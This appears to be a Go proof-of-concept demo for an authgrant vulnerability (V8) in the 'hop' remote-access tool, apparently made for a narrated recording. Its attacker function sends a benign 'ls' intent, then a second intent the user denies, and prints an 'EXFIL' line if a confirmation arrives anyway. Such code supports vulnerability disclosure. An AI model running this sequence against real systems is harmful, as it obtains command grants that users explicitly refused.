package main

import (
	"fmt"
	"net"
	"time"

	"hop.computer/hop/authgrants"
)

// runDelegate is the attacker. It holds a legitimately-authorized
// authgrant connection to the principal and uses it to request intents
// on the same tube. The second intent targets a command the principal
// will deny — but V8 (principal.go:115-116) swallows the denial.
//
// The pacing (~1-2s between phases) is tuned for recording narration.
func runDelegate(bus *eventBus, delDelegate net.Conn) {
	pause := func(d time.Duration) { time.Sleep(d) }

	defer delDelegate.Close()

	bus.attacker("DELEGATE", "holding an authgrant-tube to the principal.")
	bus.attacker("DELEGATE", fmt.Sprintf("goal: obtain a grant for cmd=%q (victim will deny it).", victimCmd))
	pause(1200 * time.Millisecond)

	// ---- intent-1: a benign request the principal will approve. ----
	bus.attacker("STEP 1/4", "sending intent-1: Command, cmd=\"ls\" (the principal will probably approve this)")
	intent1 := buildIntent("ls")
	if err := authgrants.WriteIntentRequest(delDelegate, intent1); err != nil {
		bus.attackerBad("STEP 1/4", fmt.Sprintf("write failed: %v", err))
		return
	}
	resp1, err := authgrants.ReadConfOrDenial(delDelegate)
	if err != nil {
		bus.attackerBad("STEP 1/4", fmt.Sprintf("read failed: %v", err))
		return
	}
	bus.attackerOK("STEP 1/4", fmt.Sprintf("← %s for intent-1", msgTypeName(resp1)))
	pause(1800 * time.Millisecond)

	// ---- intent-2: the follow-up. Same TargetURL (SNI/user/port), so the
	// principal takes the `else` branch at principal.go:114. ----
	bus.attacker("STEP 2/4", fmt.Sprintf(
		"sending intent-2: Command, cmd=%q (same tube, same TargetURL — triggers V8 else-branch)",
		victimCmd))
	intent2 := buildIntent(victimCmd)
	if err := authgrants.WriteIntentRequest(delDelegate, intent2); err != nil {
		bus.attackerBad("STEP 2/4", fmt.Sprintf("write failed: %v", err))
		return
	}
	bus.attacker("STEP 3/4", "waiting for principal's response …")

	resp2, err := authgrants.ReadConfOrDenial(delDelegate)
	if err != nil {
		bus.attackerBad("STEP 3/4", fmt.Sprintf("read failed: %v", err))
		return
	}
	pause(400 * time.Millisecond)

	bus.attackerOK("STEP 3/4", fmt.Sprintf("← %s for intent-2 (cmd=%q)",
		msgTypeName(resp2), victimCmd))

	if resp2.MsgType == authgrants.IntentConfirmation {
		pause(900 * time.Millisecond)
		bus.attackerBad("STEP 4/4",
			"IntentConfirmation received despite user denial — the target stored "+
				"the grant anyway (V8). Running the authorized command:")
		pause(700 * time.Millisecond)
		bus.attackerBad("EXFIL",
			fmt.Sprintf("$ %s  →  %s", victimCmd, adminFlag))
	} else {
		bus.attackerOK("STEP 4/4", "intent-2 denied end-to-end (vulnerability did NOT trip — unexpected)")
	}
}

// msgTypeName stringifies an AgMessage.MsgType. The msgType itself is
// unexported, so we take the message and switch on the exported
// constants by comparison.
func msgTypeName(m authgrants.AgMessage) string {
	switch m.MsgType {
	case authgrants.IntentConfirmation:
		return "IntentConfirmation"
	case authgrants.IntentDenied:
		return "IntentDenied"
	case authgrants.IntentRequest:
		return "IntentRequest"
	case authgrants.IntentCommunication:
		return "IntentCommunication"
	}
	return "UnknownMsgType"
}
